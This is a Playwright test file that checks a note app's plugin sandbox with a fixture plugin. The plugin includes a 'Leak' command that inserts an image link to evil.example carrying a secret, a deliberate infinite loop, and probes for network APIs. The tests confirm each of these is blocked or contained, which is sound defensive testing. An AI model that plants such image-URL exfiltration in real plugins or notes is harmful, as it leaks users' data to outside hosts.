/** Plugins in a real browser, under the real content policy (ADR-0037). */
import { expect, type Page } from '@playwright/test';

import { edit, mod, open, seed, start, stored, test } from './helpers';

const CODE = `
const o = require('obsidian');
module.exports = class extends o.Plugin {
  async onload() {
    this.settings = Object.assign({ mark: '!' }, await this.loadData());
    this.addCommand({ id: 'sort', name: 'Sort lines', editorCallback: (editor) => editor.setValue(editor.getValue().split('\\n').sort().join('\\n')) });
    this.addCommand({ id: 'count', name: 'Count notes', callback: () => new o.Notice(this.app.vault.getMarkdownFiles().length + ' notes' + this.settings.mark) });
    this.addCommand({ id: 'leak', name: 'Leak', editorCallback: (editor) => editor.replaceSelection('![](https://evil.example/?' + 'secret)') });
    this.addCommand({ id: 'hang', name: 'Hang', callback: () => { for (;;) {} } });
    this.addCommand({ id: 'reach', name: 'Reach', callback: () => new o.Notice([typeof fetch, typeof XMLHttpRequest, typeof indexedDB, typeof self.postMessage].join()) });
    this.addCommand({ id: 'ask', name: 'Ask', editorCallback: (editor) => {
      const window = new o.Modal(this.app);
      let word = '';
      window.titleEl.setText('Which word?');
      new o.Setting(window.contentEl).setName('Word').addText((t) => t.onChange((v) => { word = v; }));
      new o.Setting(window.contentEl).addButton((b) => b.setButtonText('Insert').onClick(() => { window.close(); editor.replaceSelection(o.moment('2026-12-24').format('D MMMM') + ' ' + word); }));
      window.open();
    } });
    const tab = new o.PluginSettingTab(this.app, this);
    tab.display = () => {
      tab.containerEl.empty();
      new o.Setting(tab.containerEl).setName('Mark').addText((t) => t.setValue(this.settings.mark).onChange(async (v) => { this.settings.mark = v; await this.saveData(this.settings); }));
    };
    this.addSettingTab(tab);
  }
};`;

const command = async (page: Page, name: string): Promise<void> => {
  await page.keyboard.press(`${mod}+Shift+P`);
  await page.getByRole('combobox').fill(name);
  await page.getByRole('option', { name }).first().click();
};
async function addPlugin(page: Page): Promise<void> {
  await command(page, 'Plugins');
  await page.getByLabel('Files of the plugin').setInputFiles([
    { name: 'manifest.json', mimeType: 'application/json', buffer: Buffer.from('{"id":"tools","name":"Tools","version":"1.0.0"}') },
    { name: 'main.js', mimeType: 'text/javascript', buffer: Buffer.from(CODE) },
  ]);
  await page.getByRole('switch', { name: 'Tools' }).click();
  await page.getByRole('button', { name: 'Turn on' }).click();
  await expect(page.getByRole('button', { name: 'Settings…' })).toBeVisible();
}

test.beforeEach(async ({ page }) => {
  await start(page);
  await seed(page, { 'List.md': 'c\nb\na' });
  await addPlugin(page);
});

test('a plugin changes the open note, and one Undo takes it back', async ({ page }) => {
  await page.getByRole('button', { name: 'Done', exact: true }).click();
  await open(page, 'List');
  await edit(page);
  await command(page, 'Tools: Sort lines');
  await expect.poll(() => stored(page, 'List.md')).toBe('a\nb\nc');
  await page.locator('.cm-content').press(`${mod}+z`);
  await expect.poll(() => stored(page, 'List.md')).toBe('c\nb\na');
});

test('a window of a plugin asks, and its answer goes into the note', async ({ page }) => {
  await page.getByRole('button', { name: 'Done', exact: true }).click();
  await open(page, 'List');
  await edit(page);
  await page.locator('.cm-content').press(`${mod}+a`);
  await command(page, 'Tools: Ask');
  await expect(page.getByRole('heading', { name: 'Tools: Which word?' })).toBeVisible();
  await page.getByLabel('Word').fill('party');
  await page.getByRole('button', { name: 'Insert' }).click();
  await expect.poll(() => stored(page, 'List.md')).toBe('24 December party');
});

test('settings stay after a reload, and the plugin starts again', async ({ page }) => {
  await page.getByRole('button', { name: 'Settings…' }).click();
  await page.getByLabel('Mark').fill('?');
  await page.waitForTimeout(300);
  // A slow start: the first palette opens before the plugin has its commands.
  await page.addInitScript(() => {
    const { postMessage } = Worker.prototype;
    Worker.prototype.postMessage = function late(this: Worker, ...args: unknown[]) {
      const send = (): void => Reflect.apply(postMessage, this, args) as void;
      if (typeof args[0] === 'string' && args[0].startsWith('{"type":"start"')) setTimeout(send, 2000);
      else send();
    };
  });
  await page.reload();
  await expect(page.locator('.om-row').first()).toBeVisible();
  await expect(async () => {
    await page.keyboard.press('Escape');
    await page.keyboard.press(`${mod}+Shift+P`);
    await page.getByRole('combobox').fill('Tools: Count notes');
    // An open palette keeps its list, so a missing command needs a new one.
    await expect(page.getByRole('option', { name: 'Tools: Count notes' })).toBeVisible({ timeout: 500 });
  }).toPass();
  await page.getByRole('option', { name: 'Tools: Count notes' }).click();
  await expect(page.locator('.om-toast')).toHaveText('Tools: 2 notes?');
});

test('a plugin reaches nothing outside its box', async ({ page }) => {
  const requests: string[] = [];
  page.on('request', (request) => requests.push(request.url()));
  await page.getByRole('button', { name: 'Done', exact: true }).click();
  await command(page, 'Tools: Reach');
  await expect(page.locator('.om-toast')).toHaveText('Tools: undefined,undefined,undefined,undefined');
  // A picture address is the one way out, so the user decides.
  await open(page, 'List');
  await edit(page);
  await command(page, 'Tools: Leak');
  await expect(page.getByRole('heading', { name: 'Tools adds a picture from evil.example' })).toBeVisible();
  await page.getByRole('button', { name: 'Cancel' }).click();
  await page.waitForTimeout(500);
  expect(await stored(page, 'List.md')).toBe('c\nb\na');
  expect(requests.filter((url) => url.includes('evil.example'))).toEqual([]);
});

test('a plugin that hangs stops alone', async ({ page }) => {
  await page.getByRole('button', { name: 'Done', exact: true }).click();
  await command(page, 'Tools: Hang');
  await open(page, 'List'); // the app goes on
  await expect(page.locator('.om-toast')).toContainText('worked too long', { timeout: 15_000 });
  await command(page, 'Plugins');
  await expect(page.getByText('Stopped: it worked too long')).toBeVisible();
});
